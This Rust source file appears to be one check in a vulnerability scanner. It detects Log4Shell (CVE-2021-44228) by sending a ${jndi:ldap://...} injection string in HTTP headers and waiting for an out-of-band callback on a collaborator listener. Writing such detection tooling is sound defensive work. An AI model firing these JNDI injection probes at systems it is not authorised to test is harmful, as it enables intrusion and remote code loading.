use std::time::{Duration, Instant};

use crate::catch::Hit;
use crate::checks::{fetch, record, Check, Meta, RunContext};
use crate::http::Request;
use crate::verdict::{CheckResult, Evidence, Verdict};

pub struct Log4Shell;

static META: Meta = Meta {
    id: "cve-2021-44228",
    cve: "CVE-2021-44228",
    title: "Log4j JNDI lookup injection (Log4Shell)",
    description: "Sends benign ${jndi:ldap://...} probe strings in X-Api-Version and User-Agent and confirms exploitation only through a callback on the collaborator catch socket.",
};

static TOKEN: &str = "breacher44228";
static WAIT_WINDOW: Duration = Duration::from_millis(1500);

fn payload(ctx: &RunContext) -> (String, u16, String) {
    match (ctx.collaborator, ctx.catcher) {
        (Some(host), Some(catcher)) => (host.to_string(), catcher.port(), TOKEN.to_string()),
        (Some(host), None) => (host.to_string(), 1389, TOKEN.to_string()),
        _ => (
            "breacher-oob.invalid".to_string(),
            9,
            "unconfirmed".to_string(),
        ),
    }
}

fn probe_request(ctx: &RunContext) -> Request {
    let (host, port, token) = payload(ctx);
    let payload = format!("${{jndi:ldap://{host}:{port}/{token}}}");
    Request::get("/")
        .with_header("X-Api-Version", &payload)
        .with_header("User-Agent", &payload)
}

fn hit_for_token(hits: &[Hit]) -> Option<String> {
    hits.iter()
        .find(|hit| hit.line.contains(TOKEN) || hit.line.contains("callback"))
        .map(|hit| format!("{} -> {}", hit.source, hit.line))
}

fn wait_for_callback(ctx: &RunContext) -> Option<String> {
    let catcher = ctx.catcher?;
    let deadline = Instant::now() + WAIT_WINDOW;
    loop {
        if let Some(described) = hit_for_token(&catcher.hits()) {
            return Some(described);
        }
        if Instant::now() >= deadline {
            return None;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
}

impl Check for Log4Shell {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        let request = probe_request(ctx);
        let response = match fetch(ctx, &request) {
            Ok(response) => response,
            Err(err) => {
                return CheckResult::new(
                    META.id,
                    META.cve,
                    META.title,
                    Verdict::Unknown,
                    format!("probe failed: {err}"),
                )
                .with_evidence(vec![Evidence::new(request.excerpt(), err)]);
            }
        };
        let mut evidence = vec![record(&request, &response)];
        match wait_for_callback(ctx) {
            Some(callback) => {
                evidence.push(Evidence::new(
                    format!("jndi token {TOKEN}"),
                    format!("catch socket hit: {callback}"),
                ));
                CheckResult::new(
                    META.id,
                    META.cve,
                    META.title,
                    Verdict::Vulnerable,
                    format!("jndi callback observed on collaborator socket: {callback}"),
                )
                .with_evidence(evidence)
            }
            None => {
                let reason = if ctx.catcher.is_some() {
                    format!("no callback observed within wait window (token {TOKEN})")
                } else {
                    format!(
                        "needs-oob: probe sent with token {TOKEN}, supply --collaborator and --listen to confirm callbacks"
                    )
                };
                CheckResult::new(META.id, META.cve, META.title, Verdict::Unknown, reason)
                    .with_evidence(evidence)
            }
        }
    }
}
